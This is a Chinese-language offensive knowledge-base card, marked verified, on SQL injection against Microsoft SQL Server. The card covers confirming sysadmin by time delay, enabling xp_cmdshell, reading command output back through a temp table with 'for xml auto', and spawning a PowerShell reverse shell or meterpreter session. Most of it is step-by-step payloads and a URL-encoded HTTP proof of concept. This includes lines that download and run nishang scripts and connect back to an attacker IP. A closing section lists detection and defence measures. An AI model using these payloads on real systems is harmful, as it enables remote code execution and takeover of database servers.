---
id: web-generic-sqli-mssql-xp-cmdshell-temp-table-for-xml-auto-readback-powershell-reverse
title: MSSQL 注入点确认 sysadmin 后开 xp_cmdshell：create table temp + insert into temp exec xp_cmdshell 捕获命令输出，for xml auto + substring 读回；ping 测出网后用 xp_cmdshell 调 PowerShell 加载 nishang Invoke-PowerShellTcp / Invoke-Shellcode 反弹 meterpreter
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-injection-xp-cmdshell-temp-table-for-xml-auto-readback-reverse
tags:
- mssql
- sql-injection
- xp-cmdshell
- stacked-query
- blind
- command-execution
- powershell
- reverse-shell
- temp-table
- for-xml-auto
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1507
  verified_at: '2026-12-22T05:49:35+08:00'
  notes: 已对照原文正文核对：@@version、IS_SRVROLEMEMBER(sysadmin)+waitfor delay 0:0:5、sp_configure 开 xp_cmdshell、create table temp 与 insert into temp exec xp_cmdshell、for xml auto+substring 读回、ping 测出网、Invoke-PowerShellTcp/Invoke-Shellcode 反弹、drop table temp、ms15-051 提权未成都与原文一致（原文命令笔误 nv 按 nc 理解）；原文 32 张图未落盘，卡内未依赖图内独有细节；未设 affected_versions；dedup_review 对 for-r-path-discovery-unicode-table、bulkinsert-readback、mshta-c2、stacked-xp-cmdshell 的事实描述核对无误，读回方式/目标/后续链不同，差异成立，非同链。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-xp-cmdshell-temp-table-for-xml-auto-readback-powershell-reverse/
draft: false
kb_aliases:
- MSSQL 注入 xp_cmdshell 回显
- insert into temp exec master..xp_cmdshell
- for xml auto substring 读命令输出
- IS_SRVROLEMEMBER sysadmin waitfor delay
- sp_configure xp_cmdshell 1
- xp_cmdshell 反弹 PowerShell
- Invoke-Shellcode meterpreter xp_cmdshell
- SQL 注入 站库分离 命令回显
---

## 一句话结论

MSSQL 注入点（原文 `http://host/?page=1`，可堆叠语句）先用 `and @@version>0--` 拿版本、`;if IS_SRVROLEMEMBER('sysadmin')=1 waitfor delay '0:0:5'--` 凭延时确认是 sysadmin，再用 `sp_configure` 把 `xp_cmdshell` 打开；命令没有直接回显，就 `create table temp(id int identity(1,1),a varchar(8000))` → `insert into temp exec master.dbo.xp_cmdshell 'ipconfig /all'` 把输出写进临时表，再用 `and (select substring((select a from temp for xml auto),1,4000))>0--` 把表内容带出来；`ping` 确认数据库主机能出网后，`exec master..xp_cmdshell 'powershell IEX (New-Object Net.WebClient).DownloadString("…/Invoke-PowerShellTcp.ps1");Invoke-PowerShellTcp -Reverse …'` 或 `Invoke-Shellcode` 直接反弹 shell/meterpreter。

## 原理

- **指纹**：`?page=1 and @@version>0 --` 判断注入点与数据库版本（原文：SQL Server 2008 R2，数据库主机 Win2008/Win7 系）。
- **权限确认**：`?page=1;if IS_SRVROLEMEMBER('sysadmin')=1 waitfor delay '0:0:5' --`——有 5 秒延时说明当前连接是 sysadmin（dba 权限），才谈得上开 xp_cmdshell。
- **开启 xp_cmdshell**：`EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;`（sysadmin 才可执行）。
- **无回显的回读（临时表 + for xml auto）**：注入口没有命令回显（站库分离），原文建带自增列 `id` 的临时表 `temp(id int identity(1,1),a varchar(8000))`，用 `insert into temp exec master.dbo.xp_cmdshell 'ipconfig /all'` 把 `xp_cmdshell` 的结果集直接插入表；读取时 `select a from temp for xml auto` 把多行内容拼成 XML 文本（带标签），再 `substring(…,1,4000)` 截到 4000 字符，用 `and (select substring((select a from temp for xml auto),1,4000))>0--` 作为注入表达式——按布尔/报错的差异（nvarchar 与 0 比较时的类型转换行为）逐段读出，多行结果拼在一起看。
- **出网确认**：`exec master..xp_cmdshell 'ping <攻击者IP>'`（原文 ping 10.101.101.16），确认数据库主机可以连外网后再决定用回连。
- **反弹 shell**：`xp_cmdshell 'powershell IEX (New-Object Net.WebClient).DownloadString(''http://…/Invoke-PowerShellTcp.ps1'');Invoke-PowerShellTcp -Reverse -IPAddress … -port 8888'`，本地 `nc -lvvp 8888` 等回连；或 `IEX(...Invoke-Shellcode.ps1) Invoke-Shellcode -payload windows/meterpreter/reverse_https -lhost … -lport 4444 -force` 拿 meterpreter。
- **清理**：`drop table temp`。
- **局限（原文）**：这样的数据库/服务账户权限不一定高，原文随后尝试用 `Invoke-ReflectivePEInjection` 跑 ms15-051 提权到 SYSTEM 未成功。

## 触发条件

- 存在 MSSQL 注入点，可堆叠（`;` 分隔）或至少可执行子查询；原文参数为 `?page=1`。
- 当前数据库账号为 sysadmin（或用 `IS_SRVROLEMEMBER` 测得是）。
- 拥有 `sp_configure`/`xp_cmdshell` 权限，或已启用。
- 有把查询结果带出的信道（布尔/时间盲、报错回显或页面差异）；以及数据库主机可出网（用于回连）。

## 利用步骤

1. `?page=1 and @@version>0 --`：确认 MSSQL 与版本。
2. `?page=1;if IS_SRVROLEMEMBER('sysadmin')=1 waitfor delay '0:0:5' --`：延时即 sysadmin。
3. 打开 xp_cmdshell：`EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;`。
4. 建临时表：`?page=1;create table temp(id int identity(1,1),a varchar(8000));--`
5. 写入命令输出：`?page=1;insert into temp exec master.dbo.xp_cmdshell 'ipconfig /all';--`
6. 回读：`?page=1 and (select substring((select a from temp for xml auto),1,4000))>0--`（反复/二分读）。
7. `exec master..xp_cmdshell 'ping <ip>'` 确认出网。
8. 反弹：`xp_cmdshell 'powershell IEX (New-Object Net.WebClient).DownloadString(''http://…/Invoke-PowerShellTcp.ps1'');Invoke-PowerShellTcp -Reverse -IPAddress … -port 8888'`（本地 `nc -lvvp 8888` 监听）；或 `Invoke-Shellcode -payload windows/meterpreter/reverse_https -lhost … -lport 4444 -force`。
9. `drop table temp` 清理。

## PoC

```http
# 版本
GET /?page=1%20and%20@@version%3E0%20-- HTTP/1.1

# sysadmin 确认（延时 5s）
GET /?page=1;if%20IS_SRVROLEMEMBER('sysadmin')=1%20waitfor%20delay%20'0:0:5'%20-- HTTP/1.1

# 开启 xp_cmdshell
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;

# 临时表 + 捕获输出 + 回读
GET /?page=1;create%20table%20temp(id%20int%20identity(1,1),a%20varchar(8000));-- HTTP/1.1
GET /?page=1;insert%20into%20temp%20exec%20master.dbo.xp_cmdshell%20'ipconfig%20/all';-- HTTP/1.1
GET /?page=1%20and%20(select%20substring((select%20a%20from%20temp%20for%20xml%20auto),1,4000))%3E0-- HTTP/1.1

# 出网确认
GET /?page=1;exec%20master..xp_cmdshell%20'ping%20<attacker-ip>';-- HTTP/1.1

# 反弹 PowerShell（nc -lvvp 8888）
GET /?page=1;exec%20master..xp_cmdshell%20'powershell%20IEX%20(New-Object%20Net.WebClient).DownloadString(''http://<web>/Invoke-PowerShellTcp.ps1'');Invoke-PowerShellTcp%20-Reverse%20-IPAddress%20<attacker-ip>%20-port%208888';-- HTTP/1.1

# 清理
GET /?page=1;drop%20table%20temp;-- HTTP/1.1
```

## 变体与关联

- [[web-generic-sqli-mssql-stacked-xp-cmdshell]]：同 primitive（堆叠注入开 xp_cmdshell）的通用卡。
- [[web-generic-sqli-mssql-noecho-command-output-bulkinsert-readback]]：另一种无回显回读（输出重定向到文件 + BULK INSERT + FOR XML PATH 报错回显）。
- [[web-generic-sqli-mssql-stored-proc-login-stacked-xpcmdshell]]：登录框存储过程堆叠 xp_cmdshell。
- [[web-generic-sqli-mssql-ole-fso-vbs-downloader-wscript-shell-run]]、[[web-generic-sqli-mssql-ole-adodb-stream-hex-direct-file-write]]：OLE 自动化系变体。
- 变体：`for xml auto` 可换 `for xml path('')`；`substring` 位移逐段读；不能堆叠时改用 `xp_cmdshell` 之外的 OLE 自动化（`sp_oacreate`）。

## 检测与防御

- **SQL 日志/监控**：`xp_cmdshell`、`sp_configure`、`IS_SRVROLEMEMBER`、`waitfor delay`、`create table temp`、`for xml auto` 等关键词；SQL Server 默认跟踪/审计中对 `xp_cmdshell` 的调用告警。
- **账号**：应用连接串不要用 sysadmin；最小权限、禁用不必要的 `xp_cmdshell` 与 `show advanced options`。
- **数据库主机**：限制数据库服务器的出网（出站白名单）；监控 powershell/nishang/cmd 子进程由 sqlservr.exe 拉起。
- **Web**：参数化查询；WAF 拦 `;exec`、`waitfor delay`。
